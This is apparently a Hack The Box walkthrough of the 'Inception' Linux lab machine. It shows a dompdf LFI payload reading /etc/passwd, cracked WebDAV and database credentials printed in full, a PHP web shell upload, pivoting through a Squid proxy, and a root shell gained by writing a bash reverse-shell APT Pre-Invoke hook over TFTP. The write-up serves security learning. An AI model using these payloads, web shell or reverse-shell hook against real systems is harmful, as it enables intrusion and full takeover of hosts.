---
layout: writeup
title: "Inception"
subtitle: "From an exposed dompdf version to a WebDAV upload, a Squid proxy into the internal network, and root through a cron-run apt hook."
description: "A Hack The Box Linux machine walkthrough covering dompdf LFI (CVE-2014-2383), a leaked WebDAV credential, Squid proxy pivoting with proxychains, and root via an APT pre-invoke hook."
permalink: /writeups/inception/
date: 2026-12-07
platform: Hack The Box
os: Linux
tags: [Web, LFI, WebDAV, Squid, Pivoting, APT, Privilege Escalation]
---

## Enumeration

We start with an nmap scan.

```
PORT     STATE SERVICE     REASON         VERSION
80/tcp   open  http        syn-ack ttl 62 Apache httpd 2.4.18 ((Ubuntu))
| http-methods:
|_  Supported Methods: OPTIONS GET HEAD POST
3128/tcp open  squid-http? syn-ack ttl 62
```

Port 80 is a signup page and port 3128 is a Squid proxy.

![The landing page on port 80]({{ '/assets/writeups/inception/01-homepage.png' | relative_url }})

Next, I brute forced directories with ffuf.

```
ffuf -u http://inception.htb/FUZZ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-small-directories.txt:FUZZ


dompdf                  [Status: 301, Size: 315, Words: 20, Lines: 10, Duration: 270ms] , this directory sticks out to me
```

`dompdf` stands out. The Squid banner version is:

```
squid/3.5.12
```

Going into `/dompdf` shows a `VERSION` file that leaks the version: `0.6.0`.

This version is associated with an LFI CVE: [CVE-2014-2383](https://nvd.nist.gov/vuln/detail/CVE-2014-2383).

The web interface takes this form:

```txt
http://example/dompdf.php?input_file=php://filter/read=convert.base64-encode/resource=<PATH_TO_THE_FILE>
```

The vulnerability requires the configuration flag `DOMPDF_ENABLE_PHP` to be set.

![Burp Repeater showing the LFI request against /etc/passwd]({{ '/assets/writeups/inception/02-lfi-burp-request.png' | relative_url }})

And indeed it works. The response is base64, so I decoded it:

```
echo 'cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4Kc3lzOng6MzozOnN5czovZGV2Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L3Vzci9zYmluL25vbG9naW4KbWFuOng6NjoxMjptYW46L3Zhci9jYWNoZS9tYW46L3Vzci9zYmluL25vbG9naW4KbHA6eDo3Ojc6bHA6L3Zhci9zcG9vbC9scGQ6L3Vzci9zYmluL25vbG9naW4KbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovdXNyL3NiaW4vbm9sb2dpbgpuZXdzOng6OTo5Om5ld3M6L3Zhci9zcG9vbC9uZXdzOi91c3Ivc2Jpbi9ub2xvZ2luCnV1Y3A6eDoxMDoxMDp1dWNwOi92YXIvc3Bvb2wvdXVjcDovdXNyL3NiaW4vbm9sb2dpbgpwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L3Vzci9zYmluL25vbG9naW4Kd3d3LWRhdGE6eDozMzozMzp3d3ctZGF0YTovdmFyL3d3dzovdXNyL3NiaW4vbm9sb2dpbgpiYWNrdXA6eDozNDozNDpiYWNrdXA6L3Zhci9iYWNrdXBzOi91c3Ivc2Jpbi9ub2xvZ2luCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L3Vzci9zYmluL25vbG9naW4KaXJjOng6Mzk6Mzk6aXJjZDovdmFyL3J1bi9pcmNkOi91c3Ivc2Jpbi9ub2xvZ2luCmduYXRzOng6NDE6NDE6R25hdHMgQnVnLVJlcG9ydGluZyBTeXN0ZW0gKGFkbWluKTovdmFyL2xpYi9nbmF0czovdXNyL3NiaW4vbm9sb2dpbgpub2JvZHk6eDo2NTUzNDo2NTUzNDpub2JvZHk6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5c3RlbWQtdGltZXN5bmM6eDoxMDA6MTAyOnN5c3RlbWQgVGltZSBTeW5jaHJvbml6YXRpb24sLCw6L3J1bi9zeXN0ZW1kOi9iaW4vZmFsc2UKc3lzdGVtZC1uZXR3b3JrOng6MTAxOjEwMzpzeXN0ZW1kIE5ldHdvcmsgTWFuYWdlbWVudCwsLDovcnVuL3N5c3RlbWQvbmV0aWY6L2Jpbi9mYWxzZQpzeXN0ZW1kLXJlc29sdmU6eDoxMDI6MTA0OnN5c3RlbWQgUmVzb2x2ZXIsLCw6L3J1bi9zeXN0ZW1kL3Jlc29sdmU6L2Jpbi9mYWxzZQpzeXN0ZW1kLWJ1cy1wcm94eTp4OjEwMzoxMDU6c3lzdGVtZCBCdXMgUHJveHksLCw6L3J1bi9zeXN0ZW1kOi9iaW4vZmFsc2UKc3lzbG9nOng6MTA0OjEwODo6L2hvbWUvc3lzbG9nOi9iaW4vZmFsc2UKX2FwdDp4OjEwNTo2NTUzNDo6L25vbmV4aXN0ZW50Oi9iaW4vZmFsc2UKc3NoZDp4OjEwNjo2NTUzNDo6L3Zhci9ydW4vc3NoZDovdXNyL3NiaW4vbm9sb2dpbgpjb2JiOng6MTAwMDoxMDAwOjovaG9tZS9jb2JiOi9iaW4vYmFzaAo=' | base64 -d > passwd.txt
```

```
cat passwd.txt
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
systemd-timesync:x:100:102:systemd Time Synchronization,,,:/run/systemd:/bin/false
systemd-network:x:101:103:systemd Network Management,,,:/run/systemd/netif:/bin/false
systemd-resolve:x:102:104:systemd Resolver,,,:/run/systemd/resolve:/bin/false
systemd-bus-proxy:x:103:105:systemd Bus Proxy,,,:/run/systemd:/bin/false
syslog:x:104:108::/home/syslog:/bin/false
_apt:x:105:65534::/nonexistent:/bin/false
sshd:x:106:65534::/var/run/sshd:/usr/sbin/nologin
cobb:x:1000:1000::/home/cobb:/bin/bash
```

The only real user on the box is `cobb`.

## Foothold

After spending a lot of time trying to get RCE through the LFI, I went back over my steps and started checking for web config files in the webroot.

![The Apache virtual host config, which exposes the WebDAV path and the password file]({{ '/assets/writeups/inception/03-apache-webdav-config.png' | relative_url }})

That's how I found this file:

```
/var/www/html/webdav_test_inception/webdav.passwd
```

The Apache config also exposes `/webdav_test_inception`, protected with Basic auth.

![The 403 Forbidden response for /webdav_test_inception]({{ '/assets/writeups/inception/04-webdav-forbidden.png' | relative_url }})

The hash in `webdav.passwd` is an Apache MD5 (`apr1`) hash, and it cracks quickly:

```
hashcat -m 1600 '$apr1$8rO7Smi4$yqn7H.GvJFtsTou1a7VME0' /usr/share/wordlists/rockyou.txt --show
$apr1$8rO7Smi4$yqn7H.GvJFtsTou1a7VME0:babygurl69
```

The browser login still returns Forbidden. WebDAV allows direct uploads with these credentials, so I used PUT instead of browsing.

With uploads working, I wrote a PHP shell into the WebDAV folder and ran commands through it:

```
curl -u 'webdav_tester:babygurl69' "http://inception.htb/webdav_test_inception/php_shell.php?cmd=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

![Running id through the uploaded PHP shell, confirming code execution as www-data]({{ '/assets/writeups/inception/05-webdav-code-execution.png' | relative_url }})

That gives us code execution as `www-data`.

After enumerating for a while, I found a WordPress directory on the box. Its `wp-config.php` contains the database credentials.

```
curl -u 'webdav_tester:babygurl69' "http://inception.htb/webdav_test_inception/php_shell.php?cmd=cat+/var/www/html/wordpress_4.8.3/wp-config.php"
```

![wp-config.php showing the database password for root]({{ '/assets/writeups/inception/06-wp-config.png' | relative_url }})

```
root:VwPddNh7xMZyDQoByQL4
```

I needed a hint here. It pointed at the Squid proxy.

## Pivoting Through Squid

Squid is misconfigured and can reach internal hosts, so through it we can reach SSH on `127.0.0.1:22`.

To use the proxy, `proxychains.conf` should look like this:

```
cat /etc/proxychains4.conf

[ProxyList]

http 10.129.114.181 3128
```

Then I connected to SSH on the box's loopback, through the proxy, as `cobb`:

```
proxychains4 ssh cobb@127.0.0.1
```

![SSH as cobb through proxychains]({{ '/assets/writeups/inception/07-ssh-via-proxychains.png' | relative_url }})

That's the foothold as `cobb`.

## Privilege Escalation

`cobb` is in the `sudo` group, so I checked what we can run:

```
sudo -l
```

`ALL` permissions means `sudo su` gives root.

```
sudo su
```

Back on the host as root, I checked the network. The nmap TTL explains how far away the target is:

```
Linux default TTL      64
TTL seen in nmap       62   -> 2 hops
Direct neighbour       63   -> 1 hop
```

Two hops suggests a container, with the main subnet still out there.

![ifconfig on the container, showing it's on 192.168.0.10]({{ '/assets/writeups/inception/08-ifconfig-container.png' | relative_url }})

The container sits on `192.168.0.0/24`, so I ran a ping sweep to find the other hosts:

```
root@Inception:~# for i in {1..254}; do (ping -c 1 192.168.0.${i} | grep "bytes from" | grep -v "Unreachable" &); done;
64 bytes from 192.168.0.1: icmp_seq=1 ttl=64 time=0.069 ms
64 bytes from 192.168.0.10: icmp_seq=1 ttl=64 time=0.032 ms
```

Live hosts after the filter:

```
192.168.0.1     host
192.168.0.10    container (this box)
```

Next, I scanned all TCP ports on `192.168.0.1`:

```
root@Inception:~# nc -zv 192.168.0.1 1-65535 2>&1 | grep -v refused | tee scan
Connection to 192.168.0.1 21 port [tcp/ftp] succeeded!
Connection to 192.168.0.1 22 port [tcp/ssh] succeeded!
Connection to 192.168.0.1 53 port [tcp/domain] succeeded!
```

FTP accepts anonymous login, but nothing useful was there. I also needed a UDP scan:

```
root@Inception:~# nc -uzv 192.168.0.1 1-65535 2>&1 | grep -v refused
Connection to 192.168.0.1 53 port [udp/domain] succeeded!
Connection to 192.168.0.1 67 port [udp/bootps] succeeded!
Connection to 192.168.0.1 68 port [udp/bootpc] succeeded!
Connection to 192.168.0.1 69 port [udp/tftp] succeeded!
```

TFTP (UDP 69) is open.

TFTP has no read access, so I checked for write access:

```
root@Inception:~# touch does_tftp_has_any_access.txt
root@Inception:~# tftp 192.168.0.1
tftp> put does_tftp_has_any_access.txt
tftp> put does_tftp_has_any_access.txt /tmp/does_tftp_has_any_access.txt
tftp> quit
```

The file shows up over FTP, so TFTP is writable.

I then went back to FTP and remembered that I had not looked at the crontab yet. Pulling `/etc/crontab` over FTP:

```
ftp> cd /etc/
250 Directory successfully changed.
ftp> get crontab
local: crontab remote: crontab
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for crontab (826 bytes).
226 Transfer complete.
826 bytes received in 0.00 secs (3.5484 MB/s)
```

![The crontab on the host, showing apt update running every five minutes as root]({{ '/assets/writeups/inception/09-crontab.png' | relative_url }})

The crontab runs apt as root:

```
*/5 * * * *   root   apt update
30 23 * * *   root   apt upgrade -y
```

Apt loads every file in `/etc/apt/apt.conf.d` on each run, so a hook dropped there runs as root on the next cron cycle.

The `APT::Update::Pre-Invoke` hook is the one to use. Basic form:

```
echo 'APT::Update::Pre-Invoke {"/bin/bash -i";};' > /etc/apt/apt.conf.d/pwn
```

Reverse shell pointing at the container IP (`192.168.0.10`), since my own IP wasn't reachable from inside the network:

```
APT::Update::Pre-Invoke {"bash -c 'bash -i >& /dev/tcp/192.168.0.10/9001 0>&1'"}
```

I uploaded the file over TFTP into `apt.conf.d`:

```
tftp> put apt_abuse /etc/apt/apt.conf.d/00aptabuse
```

The first upload, `apt_abuse`, didn't work. Adding `00` to the front of the name got the shell, since apt reads these files in order.

Listener on the container, then wait for the next cron run:

```
nc -lvnp 9001
```

![The root shell from the apt hook, with the 00aptabuse file in place]({{ '/assets/writeups/inception/10-root-shell-apt-abuse.png' | relative_url }})

The connection came back as root on the host. That completes the box.

